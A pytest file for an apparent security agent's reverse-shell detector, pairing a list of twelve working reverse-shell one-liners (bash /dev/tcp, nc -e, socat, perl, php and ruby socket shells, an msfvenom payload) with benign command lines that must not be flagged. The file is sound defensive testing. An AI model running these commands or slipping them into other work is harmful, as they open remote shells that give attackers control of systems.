"""Reverse-shell command-line pattern matching (check 3.5, todo #11)."""
import re

import pytest

from sentinel_agent import SentinelAgent


from checks.security_suspicious import is_revshell  # noqa: E402


def _matches(cmdline):
    return is_revshell(cmdline)


MALICIOUS = [
    "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "sh -i >& /dev/udp/10.0.0.1/53 0>&1",
    "bash -c 'sh -i 2>&1 > /dev/tcp/10.0.0.1/4444 0<&2'",
    "nc -e /bin/sh 10.0.0.5 4444",
    "socat TCP:10.0.0.1:4444 exec:/bin/bash",
    "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
    "perl -e 'use Socket;socket(S,...);exec(\"/bin/sh -i\");'",
    "php -r '$sock=fsockopen(\"10.0.0.1\",4444);exec(\"/bin/sh -i <&3\");'",
    "ruby -rsocket -e 'c=TCPSocket.new(\"10.0.0.1\",4444);exec \"/bin/sh\"'",
    "python3 -c 'import socket,subprocess;subprocess.call([\"/bin/sh\"])'",
    "bash -c 'exec 5<>/dev/tcp/10.0.0.1/4444'",
    "msfvenom -p linux/x64/shell_reverse_tcp",
]

BENIGN = [
    # port reachability tests (real captures that used to be reported as attacks)
    "timeout 4 bash -c echo > /dev/tcp/192.0.2.10/22",
    "bash -c 'echo > /dev/tcp/127.0.0.1/5432' && echo open",
    "bash -c '</dev/tcp/10.0.0.5/443'",
    "nginx: worker process",
    "/usr/bin/python3 /opt/app/main.py",
    "ssh user@host",
    "perl /usr/share/app/build.pl --config prod",
    "php /var/www/artisan schedule:run",
    "python3 /opt/app/manage.py runserver",
    "ruby /usr/bin/vendor/bundle install",
    "/usr/sbin/nginx -g 'daemon off;'",
]


@pytest.mark.parametrize("cmd", MALICIOUS)
def test_malicious_detected(cmd):
    assert _matches(cmd), f"missed reverse shell: {cmd}"


@pytest.mark.parametrize("cmd", BENIGN)
def test_benign_not_flagged(cmd):
    assert not _matches(cmd), f"false positive: {cmd}"
